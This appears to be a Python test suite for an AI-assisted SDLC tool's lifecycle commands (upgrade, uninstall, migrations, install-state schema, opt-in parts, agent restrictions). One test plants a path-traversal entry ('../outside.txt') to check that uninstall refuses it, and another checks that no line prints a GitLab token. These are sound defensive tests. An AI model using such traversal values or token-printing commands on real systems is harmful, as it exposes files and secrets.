        nested = b'{"repo": "zoujagger/zouj-ai-sdlc", "ref": "v1", "inner": {"ref": "keep"}}'
        out = json.loads(lifecycle.pin(nested, self.SHA))
        self.assertEqual((out["ref"], out["inner"]["ref"]), (self.SHA, "keep"))  # only the object's own ref

    def test_0_5_0_migration_listed_never_run(self):
        """0029 S5 (AC-6): v0.4.4's signing keys and files make the 0.5.0 migration pending, human-only; upgrade
        lists it and removes nothing; once the human has removed them it is recorded as applied."""
        import os
        from unittest import mock
        from sdlc_engine import lifecycle

        os.chdir(self.root)
        self.addCleanup(os.chdir, str(ROOT))
        cfg = self.root / ".aiops" / "config.json"
        cfg.write_text(json.dumps({"profile": "strict", "require_signed_approvals": True, "approval_key_policy": "sk"}))
        signers = self.root / ".aiops" / "config" / "allowed-signers"
        signers.write_text("owner@example.com ssh-ed25519 AAAA\n")

        def upgrade():
            with (
                mock.patch.object(lifecycle, "resolve_ref", return_value=(self.SHA, None)),
                mock.patch("sdlc_engine.cli.out") as said,
            ):
                self.assertEqual(lifecycle.cmd_upgrade(self.root, ["--yes"]), 0)
            return "\n".join(str(c.args[0]) for c in said.call_args_list)

        text = upgrade()
        self.assertIn("migration 0.5.0", text)
        self.assertIn("Human-only", text)
        for what in ("allowed-signers", "require_signed_approvals", "approval_key_policy", "strict"):
            self.assertIn(what, text)
        self.assertTrue(signers.is_file())  # never removed by upgrade
        self.assertIn("strict", cfg.read_text())
        self.assertNotIn("0.5.0", json.loads((self.root / STATE).read_text())["migrations"])
        signers.unlink()
        cfg.write_text(json.dumps({"profile": "team"}))
        upgrade()
        self.assertIn("0.5.0", json.loads((self.root / STATE).read_text())["migrations"])

    def test_agent_lists_migrations_but_never_runs_them(self):
        import os
        from unittest import mock
        from sdlc_engine import approvals, lifecycle, migrations

        os.chdir(self.root)
        self.addCleanup(os.chdir, str(ROOT))
        pending = migrations.Migration("stand-in", lambda root: True, True, "sdlc stand-in --write", "a test")  # 0029
        with (
            mock.patch.object(migrations, "MIGRATIONS", [pending]),
            mock.patch.object(approvals, "running_under_agent", return_value=True),
            mock.patch.object(lifecycle, "resolve_ref", return_value=(self.SHA, None)),
            mock.patch("sdlc_engine.cli.out") as said,
        ):
            self.assertEqual(lifecycle.cmd_upgrade(self.root, ["--yes"]), 0)
        self.assertIn("sdlc stand-in --write", "\n".join(str(c.args[0]) for c in said.call_args_list))
        self.assertNotIn("stand-in", json.loads((self.root / STATE).read_text())["migrations"])

    def test_second_run_is_noop(self):
        self.assertEqual(self.upgrade("--yes").returncode, 0)
        before = self.snapshot()
        r = self.upgrade("--yes")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn(f"Already at {VERSION}", r.stdout)
        self.assertEqual(self.snapshot(), before)

    def test_dry_run_and_no_tty_write_nothing(self):
        before = self.snapshot()
        r = self.upgrade("--dry-run")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("REVIEW.md", r.stdout)
        self.assertEqual(self.snapshot(), before)
        self.assertEqual(self.upgrade().returncode, 2)
        self.assertEqual(self.snapshot(), before)
        self.assertEqual(self.upgrade("--now").returncode, 1)  # an unknown option (--force is one since 0053)

    def test_agent_never_writes_human_owned(self):
        human_owned = [
            ".github/workflows/aiops-gates.yml",
            ".github/workflows/claude.yml",
            ".claude/settings.json",
            ".aiops/config.json",
            ".github/CODEOWNERS",
        ]
        before = {rel: (self.root / rel).read_bytes() for rel in human_owned}
        st0 = json.loads((self.root / STATE).read_text())
        r = self.upgrade("--yes", env={"CLAUDECODE": "1"})
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        for rel in human_owned:
            self.assertEqual((self.root / rel).read_bytes(), before[rel], rel)
        self.assertIn(".github/workflows/aiops-gates.yml", r.stdout)
        self.assertRegex(r.stdout, r"-I -c .* \S+/lib upgrade")
        st = json.loads((self.root / STATE).read_text())
        self.assertEqual(
            st["files"][".github/workflows/aiops-gates.yml"], st0["files"][".github/workflows/aiops-gates.yml"]
        )
        self.assertEqual(st["ref"], st0["ref"])  # the human finishes the ref bump

class Backwards(RepoCase):
    """0059 S6 (AC-4, R-9, contract 4): an engine older than the repository's files changes nothing."""

    def setUp(self):
        super().setUp()
        shutil.rmtree(self.root / ".aiops")
        self.assertEqual(self.run_sdlc("init").returncode, 0)

    def older(self, *args, plugin=VERSION, files=VERSION):
        """Record these versions, then run `sdlc upgrade`: it must change no byte."""
        path = self.root / STATE
        st = json.loads(path.read_text())
        st["plugin_version"] = plugin
        for entry in st["projections"].values():
            for owner in entry["owners"].values():
                owner["version"] = files
        path.write_text(json.dumps(st))

        def snapshot():
            return {p: p.read_bytes() for p in self.root.rglob("*") if p.is_file() and ".git" not in p.parts}

        before = snapshot()
        r = self.run_sdlc("upgrade", *args)
        self.assertEqual(snapshot(), before)
        return r

    def assertRefused(self, r, found):
        self.assertEqual((r.returncode, r.stdout), (1, ""), r.stderr)
        self.assertEqual(r.stderr, (
            f"upgrade refused: this repository's files are {found} and this engine is {VERSION}, so it would put older "
            f"files back. Upgrade the engine to {found} first. Nothing was written.\n"))  # fmt: skip

    def test_refused(self):
        major, minor, patch = (int(x) for x in VERSION.split("."))
        for found in (f"{major}.{minor}.{patch + 1}", f"{major}.{minor + 1}.0", f"{major + 1}.0.0",
                      f"{major}.{minor + 1}.0rc1"):  # fmt: skip
            for args in ((), ("--dry-run",), ("--yes",)):
                with self.subTest(found=found, args=args):
                    self.assertRefused(self.older(*args, plugin=found), found)

    def test_files_bound_by_a_newer_engine(self):
        """`sdlc bind` by a newer engine changes the files' versions, not `plugin_version`."""
        self.assertEqual(self.run_sdlc("bind", "claude").returncode, 0)
        self.assertRefused(self.older("--yes", files="99.0.0"), "99.0.0")

    def test_same_or_unreadable_version_goes_on(self):
        for found in (VERSION, VERSION + "rc1", "0.1.0", "0.2.0-alpha.3", "x", 8, None, "0.9." + "9" * 5000):
            with self.subTest(found=str(found)[:20]):
                r = self.older("--dry-run", plugin=found)
                self.assertEqual(r.returncode, 0, r.stderr)


class Uninstall(RepoCase):
    """sdlc uninstall: human-only; removes only unmodified managed scaffold files, never artifacts (0004 S14)."""

    def setUp(self):
        super().setUp()
        shutil.rmtree(self.root / ".aiops")
        self.assertEqual(self.run_sdlc("init", "--with", "all").returncode, 0)
        self.d.mkdir(parents=True)
        self.write("intent", INTENT)

    def test_removes_only_unmodified_managed(self):
        (self.root / "REVIEW.md").write_text("ours\n")
        r = self.run_sdlc("uninstall", "--yes")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        for rel in (
            "CLAUDE.md",
            "Makefile",
            ".github/workflows/aiops-gates.yml",
            ".aiops/config.json",
            ".aiops/README.md",
            STATE,
        ):
            self.assertFalse((self.root / rel).exists(), rel)
        for rel in ("REVIEW.md", ".aiops/0001-csv-export/intent.md", "src/app.py", "README.md"):
            self.assertTrue((self.root / rel).exists(), rel)
        self.assertTrue((self.root / ".aiops" / "state").is_dir())
        self.assertIn("REVIEW.md", r.stdout)  # kept, and why
        self.assertNotIn(
            ".aiops/state/", (self.root / ".gitignore").read_text() if (self.root / ".gitignore").exists() else ""
        )
        self.assertIn("/plugin uninstall", r.stdout)

    def test_tampered_state_refused(self):
        st = json.loads((self.root / STATE).read_text())
        for rel in ("src/app.py", ".aiops/0001-csv-export/intent.md", "../outside.txt"):
            st["files"][rel] = {
                "sha256": sha(self.root / rel) if (self.root / rel).is_file() else "0" * 64,
                "version": VERSION,
                "human_owned": False,
            }
        (self.root / STATE).write_text(json.dumps(st))
        r = self.run_sdlc("uninstall", "--yes")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertTrue((self.root / "src" / "app.py").exists())
        self.assertTrue((self.root / ".aiops" / "0001-csv-export" / "intent.md").exists())
        self.assertRegex(r.stdout, r"refused.*src/app\.py|src/app\.py.*not a scaffold path")
        self.assertIn(".aiops/0001-csv-export/intent.md", r.stdout)

    def test_agent_refused_dry_run_allowed(self):
        before = sorted(str(p) for p in self.root.rglob("*"))
        r = self.run_sdlc("uninstall", "--yes", env={"CLAUDECODE": "1"})
        self.assertEqual(r.returncode, 1)
        self.assertIn("human", r.stderr)
        r = self.run_sdlc("uninstall", "--dry-run", env={"CLAUDECODE": "1"})
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("CLAUDE.md", r.stdout)
        self.assertEqual(sorted(str(p) for p in self.root.rglob("*")), before)
        self.assertEqual(self.run_sdlc("uninstall").returncode, 2)  # no terminal, no --yes
        self.assertEqual(sorted(str(p) for p in self.root.rglob("*")), before)


class RoundTrip(Upgrade):
    """init -> upgrade -> uninstall --dry-run touches only managed scaffold paths and install-state (AC-14)."""

    test_replaces_stale_keeps_modified_bumps_ref = test_second_run_is_noop = None
    test_dry_run_and_no_tty_write_nothing = test_agent_never_writes_human_owned = None
    test_legacy_approvals_listed_never_run = test_pin_touches_only_zouj_refs = None
    test_agent_lists_migrations_but_never_runs_them = test_pin_with_two_zouj_entries_and_another_marketplace = None

    def test_init_upgrade_uninstall_dry_run(self):
        from helpers import git

        git(self.root, "add", "-A")
        git(self.root, "commit", "-qm", "adopt zouj-ai-sdlc")
        self.assertEqual(self.upgrade("--yes").returncode, 0)
        self.assertEqual(self.run_sdlc("uninstall", "--dry-run").returncode, 0)
        touched = {ln.split(None, 1)[1] for ln in git(self.root, "status", "--porcelain", "-uall").splitlines()}
        managed = set(json.loads((self.root / STATE).read_text())["files"]) | {STATE}
        self.assertTrue(touched, "upgrade pinned the refs, so something changed")
        self.assertEqual(touched - managed, set())


class Compat(Adoption):
    """A repo initialized by 0.2.0-alpha.2 works unchanged without any new command (AC-21)."""

    test_alpha1_and_alpha2_repos_adopted = test_stack_wired_makefile_matches = None
    test_links_and_non_scaffold_files_are_never_claimed = test_upgrade_and_repair_end_to_end_on_a_release_repo = None
    test_security_scaffold_is_never_declined = None

    def test_alpha2_repo_unchanged(self):
        self.scaffold_as_released("0.2.0-alpha.2")
        self.d.mkdir(parents=True)
        self.write("intent", INTENT)
        self.assertFalse((self.root / STATE).exists())
        status = self.run_sdlc("status")
        self.assertEqual(status.returncode, 0, status.stderr)
        self.assertIn("1 BRAINSTORMING", status.stdout)
        edit = self.hook("pre-edit", self.hook_input("Write", file_path=str(self.root / "src" / "app.py"), content="x"))
        self.assertEqual(edit.returncode, 2)  # the read-only lock holds
        self.assertIn("[G-LOCK-01]", edit.stderr)
        self.assertEqual(self.run_sdlc("validate", "0001").returncode, 0)
        self.assertFalse((self.root / STATE).exists())  # nothing wrote install-state

    def test_state_without_parts_reads_as_every_part(self):
        """0007 AC-14: install-state from 0.2.0-alpha.3 has no `parts` key; every part stays managed."""
        self.assertEqual(self.run_sdlc("init", "--with", "all").returncode, 0)
        st = json.loads((self.root / STATE).read_text())
        del st["parts"]  # as 0.2.0-alpha.3 wrote it
        del st["files"]["docs/runbooks/README.md"]  # a file a later release added
        (self.root / STATE).write_text(json.dumps(st))
        (self.root / "docs" / "runbooks" / "README.md").unlink()
        (self.root / "ops" / "bands.yaml").unlink()
        rows = dict(
            reversed(line.split())
            for line in self.run_sdlc("list-installed").stdout.splitlines()
            if len(line.split()) == 2
        )
        self.assertEqual(rows["ops/bands.yaml"], "missing")
        self.assertEqual(rows["docs/runbooks/README.md"], "new")
        self.assertNotIn("Not installed", self.run_sdlc("list-installed").stdout)
        self.assertEqual(self.run_sdlc("upgrade", "--yes").returncode, 0)  # a human's run: writes everything
        self.assertTrue((self.root / "ops" / "bands.yaml").exists())
        self.assertTrue((self.root / "docs" / "runbooks" / "README.md").exists())

    def test_release_repo_without_state_keeps_every_part(self):
        """0007 AC-14: the full 0.2.0-alpha.2 scaffold with its template config and no install-state."""
        from sdlc_engine import lifecycle

        self.scaffold_as_released("0.2.0-alpha.2")
        self.assertEqual(lifecycle.installed_parts(self.root, None), sorted(lifecycle.LEGACY_PARTS))
        self.assertEqual(lifecycle.adopt(self.root)["parts"], sorted(lifecycle.LEGACY_PARTS))
        self.assertNotIn("Not installed", self.run_sdlc("list-installed").stdout)


class DslPart(RepoCase):
    """0012 S1 (AC-1): `dsl` is installed only when named, never through the "every part" fallbacks."""

    def setUp(self):
        super().setUp()
        shutil.rmtree(self.root / ".aiops")
        from sdlc_engine import lifecycle

        self.lc = lifecycle
        self.assertEqual(self.run_sdlc("init", "--with", "all").returncode, 0)

    def drop_parts_key(self):
        st = json.loads((self.root / STATE).read_text())
        del st["parts"]  # as 0.2.0-alpha.3 wrote it
        st["plugin_version"] = "0.1.0"  # real work for upgrade
        (self.root / STATE).write_text(json.dumps(st))

    def test_legacy_state_without_parts_has_no_dsl(self):
        self.drop_parts_key()
        self.assertEqual(self.lc.installed_parts(self.root, self.lc.load(self.root)), sorted(self.lc.LEGACY_PARTS))

    def test_edited_config_without_state_has_no_dsl(self):
        (self.root / STATE).unlink()
        (self.root / ".aiops" / "config.json").write_text('{"approval_key_policy": "any", "mine": true}\n')
        self.assertEqual(self.lc.installed_parts(self.root, None), sorted(self.lc.LEGACY_PARTS))

    def test_upgrade_and_repair_plan_no_dsl_file(self):
        self.drop_parts_key()
        for cmd in ("repair", "upgrade"):
            dry = self.run_sdlc(cmd, "--dry-run")
            self.assertEqual(dry.returncode, 0, dry.stdout + dry.stderr)
            self.assertNotIn("domain/", dry.stdout, cmd)

    def test_init_with_all_installs_no_dsl(self):
        self.assertFalse((self.root / "domain").exists())
        self.assertNotIn("dsl", json.loads((self.root / STATE).read_text())["parts"])


class GitLabPart(RepoCase):
    """0030 S5 (AC-8, R-7): the GitLab pipeline is the opt-in part `gitlab`, installed only by name."""

    REL = ".gitlab/aiops-gates.gitlab-ci.yml"

    def setUp(self):
        super().setUp()
        shutil.rmtree(self.root / ".aiops")

    def test_init_with_gitlab_writes_the_pipeline(self):
        r = self.run_sdlc("init", "--with", "gitlab")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        text = (self.root / self.REL).read_text()
        st = json.loads((self.root / STATE).read_text())
        self.assertIn("gitlab", st["parts"])
        self.assertTrue(st["files"][self.REL]["human_owned"])
        self.assertIn(f"ZOUJ_SDLC_REF: v{VERSION}", text)
        for needle in ('GIT_DEPTH: "0"', "merge_request_event)", "$CI_DEFAULT_BRANCH",  # S8: a case arm, not a rule
                       "$CI_COMMIT_BEFORE_SHA", "CI_MERGE_REQUEST_TARGET_BRANCH_NAME", "0" * 40,
                       "validate --all --ci --base", "GITLAB_TOKEN"):
            self.assertIn(needle, text, needle)
        for line in text.splitlines():  # the token is never echoed or printed
            if "GITLAB_TOKEN" in line:
                self.assertNotRegex(line, r"\b(echo|printf|cat|env|printenv|set -x)\b", line)

    def test_job_runs_in_every_pipeline(self):
        """0030 S8 (R1-1, R1-4): the job is in every pipeline but a tag's, so "Pipelines must succeed" can't be met by
        a pipeline without it; where it can't audit it fails; the engine goes into a fresh directory, without hooks."""
        self.assertEqual(self.run_sdlc("init", "--with", "gitlab").returncode, 0)
        text = (self.root / self.REL).read_text()
        rules = text.split("  rules:\n", 1)[1].split("\n  variables:", 1)[0]
        self.assertEqual([line.strip() for line in rules.splitlines()],
                         ["- if: $CI_COMMIT_TAG", "when: never", "- when: on_success"])
        script = text.split("  script:\n", 1)[1]
        self.assertIn('ENGINE=$(mktemp -d)', script)
        self.assertNotIn("CI_BUILDS_DIR", text)
        for line in script.splitlines():
            if " git " in f" {line} " and "-C \"$ENGINE\"" in line:
                self.assertIn("core.hooksPath=/dev/null", line)
        self.assertIn('python3 -I "$ENGINE/bin/sdlc" validate --all --ci --base', script)
        other = script.split("*)", 1)[1].split(";;", 1)[0]
        self.assertIn("exit 1", other)
        self.assertIn("merge request pipeline", other)

    def test_all_leaves_gitlab_out(self):
        self.assertEqual(self.run_sdlc("init", "--with", "all").returncode, 0)
        self.assertFalse((self.root / self.REL).exists())
        self.assertNotIn("gitlab", json.loads((self.root / STATE).read_text())["parts"])

    def test_existing_file_kept(self):
        (self.root / ".gitlab").mkdir()
        (self.root / self.REL).write_text("mine\n")
        self.assertEqual(self.run_sdlc("init", "--with", "gitlab").returncode, 0)
        self.assertEqual((self.root / self.REL).read_text(), "mine\n")


class CoreOnly(RepoCase):
    """The lifecycle commands leave the opt-in parts that aren't installed alone (0007 S4, AC-13)."""

    def setUp(self):
        super().setUp()
        shutil.rmtree(self.root / ".aiops")
        from sdlc_engine import lifecycle

        self.lc = lifecycle
        self.assertEqual(self.run_sdlc("init").returncode, 0)  # the default: core only
        self.optional = set(self.lc.scaffold_paths()) - CORE

    def files(self):
        return {
            str(p.relative_to(self.root))
            for p in self.root.rglob("*")
            if p.is_file() and p.relative_to(self.root).parts[0] != ".git"
        }

    def rows(self):
        out = self.run_sdlc("list-installed").stdout
        return {line.split()[1]: line.split()[0] for line in out.splitlines() if len(line.split()) == 2}, out

    def test_list_installed_hides_parts_not_installed(self):
        rows, out = self.rows()
        self.assertEqual(set(rows), CORE)
        self.assertEqual(set(rows.values()), {"current"})
        last = out.strip().splitlines()[-1]
        self.assertIn("Not installed (opt-in parts)", last)
        for name in self.lc.PARTS:
            self.assertIn(name, last)
        self.assertIn("sdlc setup --with", last)
        self.assertEqual(self.run_sdlc("init", "--with", "all").returncode, 0)
        self.assertNotIn("Not installed", self.rows()[1])  # every part installed: no such line

    def test_upgrade_and_repair_create_none_of_them(self):
        (self.root / "CLAUDE.md").unlink()  # real work for repair
        st = json.loads((self.root / STATE).read_text())
        st["plugin_version"] = "0.1.0"  # and for upgrade
        (self.root / STATE).write_text(json.dumps(st))
        for env in ({"CLAUDECODE": "1"}, {}):  # the agent, then the human
            for cmd in ("repair", "upgrade"):
                dry = self.run_sdlc(cmd, "--dry-run", env=env)
                self.assertEqual(dry.returncode, 0, dry.stdout + dry.stderr)
                for rel in self.optional:
                    self.assertNotIn(rel, dry.stdout, (cmd, env))
                r = self.run_sdlc(cmd, "--yes", env=env)
                self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
                self.assertEqual(self.files() & self.optional, set(), (cmd, env))
        self.assertEqual(json.loads((self.root / STATE).read_text())["parts"], [])

    def test_unrecorded_part_file_on_disk_is_unmanaged(self):
        (self.root / "ops").mkdir()
        (self.root / "ops" / "bands.yaml").write_text("metrics: []   # ours\n")
        rows, _ = self.rows()
        self.assertEqual(rows["ops/bands.yaml"], "unmanaged")
        self.assertEqual(set(rows) - {"ops/bands.yaml"}, CORE)
        self.assertEqual(self.run_sdlc("upgrade", "--yes").returncode, 0)
        self.assertEqual((self.root / "ops" / "bands.yaml").read_text(), "metrics: []   # ours\n")
        self.assertEqual(self.files() & self.optional, {"ops/bands.yaml"})  # and the rest of the part stays out


CORE = {
    ".aiops/README.md",
    ".aiops/config.json",
    ".aiops/config/protected-paths",
    ".aiops/config/readonly-exempt",
    ".aiops/config/secret-paths",
    ".aiops/config/test-paths",
    ".claude/settings.json",
    ".github/CODEOWNERS",
    ".github/pull_request_template.md",
    ".github/workflows/aiops-gates.yml",
    ".github/workflows/ci.yml",
    "CLAUDE.md",
    "Makefile",
    "REVIEW.md",
}


class Parts(unittest.TestCase):
    """defaults/scaffold-parts assigns every scaffold file to exactly one part (0007 S1, AC-15)."""

    def setUp(self):
        from sdlc_engine import lifecycle

        self.lc = lifecycle

    def test_every_scaffold_file_has_one_part(self):
        from fnmatch import fnmatchcase

        rules = self.lc.part_rules()
        for rel in self.lc.scaffold_paths():
            hits = sorted({part for part, glob in rules if fnmatchcase(rel, glob)})
            self.assertEqual(len(hits), 1, f"{rel} is in {hits or 'no part'}: fix defaults/scaffold-parts")
            self.assertEqual(self.lc.part_of(rel), hits[0])
            self.assertIn(hits[0], ("core",) + self.lc.PARTS)

    def test_every_manifest_line_matches_a_file(self):
        from fnmatch import fnmatchcase

        paths = self.lc.scaffold_paths()
        for part, glob in self.lc.part_rules():
            self.assertTrue(any(fnmatchcase(rel, glob) for rel in paths), f"{part} {glob} matches no scaffold file")

    def test_never_declined_is_core(self):
        for rel in self.lc.NEVER_DECLINED:
            self.assertEqual(self.lc.part_of(rel), "core", rel)

    def test_core_is_fourteen_files(self):  # 0029: no signer or legacy list
        core = {rel for rel in self.lc.scaffold_paths() if self.lc.part_of(rel) == "core"}
        self.assertEqual(core, CORE)
        self.assertEqual(len(self.lc.scaffold_paths()) - len(core), 23)  # the seven opt-in parts (0012: dsl; 0030: gitlab)
        self.assertEqual(self.lc.part_of("not/in/the/scaffold"), "core")  # unlisted counts as core at run time

    def test_parse_parts(self):
        self.assertEqual(self.lc.parse_parts("maintain,review"), (["maintain", "review"], None))
        self.assertEqual(self.lc.parse_parts("all"), (sorted(self.lc.LEGACY_PARTS), None))  # 0012: `all` leaves dsl out
        self.assertEqual(self.lc.parse_parts("all,dsl,gitlab"), (sorted(self.lc.PARTS), None))
        self.assertEqual(self.lc.parse_parts("dsl"), (["dsl"], None))
        self.assertEqual(set(self.lc.PARTS) - set(self.lc.LEGACY_PARTS), {"dsl", "gitlab"})  # 0030: gitlab by name
        self.assertEqual(self.lc.parse_parts("deploy,deploy"), (["deploy"], None))
        for bad in ("bogus", "core", "", "review,", "review,bogus"):
            parts, why = self.lc.parse_parts(bad)
            self.assertIsNone(parts, bad)
            for name in self.lc.PARTS:
                self.assertIn(name, why)  # the refusal lists the valid names


class Ledger(RepoCase):
    """0035 S1 (AC-1): install-state schema 2, an additive, idempotent migration read in memory only."""

    V1 = {"schema": 1, "files": {"REVIEW.md": {"sha256": "0" * 64, "version": "0.1.0", "human_owned": False}},
          "migrations": [], "plugin_version": "0.1.0"}

    def put(self, st):
        (self.root / STATE).write_text(json.dumps(st))
        return (self.root / STATE).read_bytes()

    def test_schema1_read_as_is_with_empty_projections(self):
        from sdlc_engine import lifecycle

        before = self.put(self.V1)
        st = lifecycle.load(self.root)
        self.assertEqual(st["schema"], 2)
        self.assertEqual(st["projections"], {})
        self.assertEqual(st["files"], self.V1["files"])
        self.assertEqual((self.root / STATE).read_bytes(), before)  # a read never rewrites

    def test_save_writes_schema2_sorted_and_idempotent(self):
        from sdlc_engine import lifecycle

        self.put(self.V1)
        lifecycle.save(self.root, lifecycle.load(self.root))
        once = (self.root / STATE).read_bytes()
        st = json.loads(once)
        self.assertEqual((st["schema"], st["projections"]), (2, {}))
        self.assertEqual(list(st), sorted(st))
        lifecycle.save(self.root, lifecycle.load(self.root))
        self.assertEqual((self.root / STATE).read_bytes(), once)

    def test_migrate_is_idempotent_and_additive(self):
        from sdlc_engine import lifecycle

        once = lifecycle.migrate(dict(self.V1))
        self.assertEqual(lifecycle.migrate(dict(once)), once)
        self.assertEqual({k: v for k, v in once.items() if k not in ("schema", "projections")},
                         {k: v for k, v in self.V1.items() if k != "schema"})

    def test_future_schema_refused_by_writers(self):
        from sdlc_engine import lifecycle

        before = self.put(dict(self.V1, schema=3))
        with self.assertRaises(lifecycle.LedgerVersionError) as cm:
            lifecycle.require_writable(lifecycle.load(self.root))
        self.assertIn("schema 3", str(cm.exception))
        self.assertIn("upgrade the plugin", str(cm.exception))
        for cmd in (("repair", "--yes"), ("upgrade", "--yes")):
            r = self.run_sdlc(*cmd)
            self.assertEqual(r.returncode, 1, cmd)
            self.assertIn("schema 3", r.stderr)
        self.assertEqual((self.root / STATE).read_bytes(), before)


class ProjectionLifecycle(RepoCase):
    """0035 S6 (AC-1, AC-4): list-installed, upgrade and repair act on the projections install-state records."""

    FILE = ".agents/skills/sdlc-a/SKILL.md"
    JSON = ".gemini/settings.json"
    LINK = ".opencode/sdlc-link"
    TOML = ".codex/config.toml"

    def setUp(self):
        super().setUp()
        shutil.rmtree(self.root / ".aiops")
        self.assertEqual(self.run_sdlc("init", "--with", "all").returncode, 0)
        self.version = {"gemini": 1}
        placed = engine_placed()  # 0053 S16: this checkout can't be bound for real
        placed.__enter__()
        self.addCleanup(placed.__exit__, None, None, None)
        for harness in ("codex", "gemini", "opencode", "claude"):
            self.assertEqual(self.main("bind", harness)[0], 0, harness)

    def desired(self, harness):
        from sdlc_engine import projections as P

        md = P.Projection(harness, "md-region", "GEMINI.md" if harness == "gemini" else "AGENTS.md", (harness,),
                          f"{harness} guidance\n")
        extra = {
            "codex": P.Projection("codex", "file", self.FILE, content=b"skill\n"),
            "gemini": P.Projection("gemini", "json-keys", self.JSON, names=(("sdlc-engine",),),
                                   content=({"v": self.version["gemini"]},)),
            "opencode": P.Projection("opencode", "symlink", self.LINK, content="../src"),
            "claude": P.Projection("claude", "toml-tables", self.TOML, names=("mcp_servers.sdlc-engine",),
                                   content=('command = "sdlc"\n',)),
        }[harness]
        return [md, extra]

    def main(self, *args, env=None):
        import contextlib
        import io
        import os
        from unittest.mock import patch

        from sdlc_engine import cli
        from sdlc_engine import projections as P

        out, err = io.StringIO(), io.StringIO()
        cwd = os.getcwd()
        os.chdir(self.root)  # the lifecycle commands scaffold only the repo they run in
        try:
            with patch.object(P, "desired", side_effect=self.desired), patch.object(cli, "project_root",
                                                                                    return_value=self.root), \
                    patch.dict(os.environ, env or {}), contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
                code = cli.main(list(args))
        finally:
            os.chdir(cwd)
        return code, out.getvalue(), err.getvalue()

    def ledger(self):
        return json.loads((self.root / STATE).read_text())["projections"]

    def rows(self, text):
        return {ln.split()[1]: ln.split()[0] for ln in text.splitlines() if ln.startswith("  ") and "(" in ln
                and ln.split()[0] in ("current", "stale", "modified", "missing")}

    def make_states(self):
        self.version["gemini"] = 2  # stale: the running plugin renders it differently
        (self.root / self.FILE).write_bytes(b"edited\n")  # modified
        (self.root / self.LINK).unlink()  # missing

    def test_read_only_commands_leave_bytes(self):
        self.make_states()
        before = (self.root / STATE).read_bytes()
        code, out, err = self.main("list-installed")
        self.assertEqual(code, 0, err)
        rows = self.rows(out)
        self.assertEqual(rows[self.JSON], "stale")
        self.assertEqual(rows[self.FILE], "modified")
        self.assertEqual(rows[self.LINK], "missing")
        self.assertEqual(rows[self.TOML], "current")
        self.assertEqual(rows["AGENTS.md"], "current")
        for cmd in (("upgrade", "--dry-run"), ("repair", "--dry-run"), ("status",)):
            self.main(*cmd)
        self.assertEqual((self.root / STATE).read_bytes(), before)
        self.assertFalse((self.root / self.LINK).is_symlink())
        self.assertEqual(json.loads((self.root / self.JSON).read_text())["sdlc-engine"], {"v": 1})

    def test_repair_recreates_missing_only(self):
        self.make_states()
        code, out, err = self.main("repair", "--yes")
        self.assertEqual(code, 0, out + err)
        self.assertEqual(os.readlink(self.root / self.LINK), "../src")
        self.assertEqual(json.loads((self.root / self.JSON).read_text())["sdlc-engine"], {"v": 1})  # stale kept
        self.assertEqual((self.root / self.FILE).read_bytes(), b"edited\n")
        self.assertIn(self.LINK, out)

    def test_upgrade_refreshes_stale_and_missing_keeps_modified(self):
        self.make_states()
        code, out, err = self.main("upgrade", "--yes")
        self.assertEqual(code, 0, out + err)
        self.assertEqual(json.loads((self.root / self.JSON).read_text())["sdlc-engine"], {"v": 2})
        self.assertEqual(os.readlink(self.root / self.LINK), "../src")
        self.assertEqual((self.root / self.FILE).read_bytes(), b"edited\n")
        self.assertIn(f"kept {self.FILE}", out)
        rows = self.rows(self.main("list-installed")[1])
        self.assertEqual(rows[self.JSON], "current")
        self.assertEqual(rows[self.FILE], "modified")

    def test_agent_never_writes_locked_or_human_owned(self):
        self.make_states()
        before = (self.root / self.JSON).read_bytes()
        code, out, err = self.main("upgrade", "--yes", env={"CLAUDECODE": "1"})  # no active intent: locked
        self.assertEqual(code, 0, out + err)
        self.assertEqual((self.root / self.JSON).read_bytes(), before)
        self.assertIn(self.JSON, out.split("for:")[-1])
        self.assertIn("-I", out)

    def test_unbind_keeps_modified_lists_it(self):
        (self.root / self.FILE).write_bytes(b"edited\n")
        code, out, err = self.main("unbind", "codex")
        self.assertEqual(code, 0, err)
        self.assertIn(f"kept {self.FILE}", out)
        self.assertEqual((self.root / self.FILE).read_bytes(), b"edited\n")
        self.assertEqual(list(self.ledger()[self.FILE]["owners"]), ["codex"])
        self.assertNotIn("codex", self.ledger()["AGENTS.md"]["owners"])

    def test_repair_and_upgrade_adopt_0033_regions(self):
        from sdlc_engine import bindings

        self.main("unbind", "gemini")
        self.assertNotIn("GEMINI.md", self.ledger())
        bindings.bind(self.root, "gemini")  # 0033: a region, no ledger entry
        self.assertEqual(self.main("repair", "--yes")[0], 0)
        self.assertIn("gemini", self.ledger()["GEMINI.md"]["owners"])


if __name__ == "__main__":
    unittest.main()
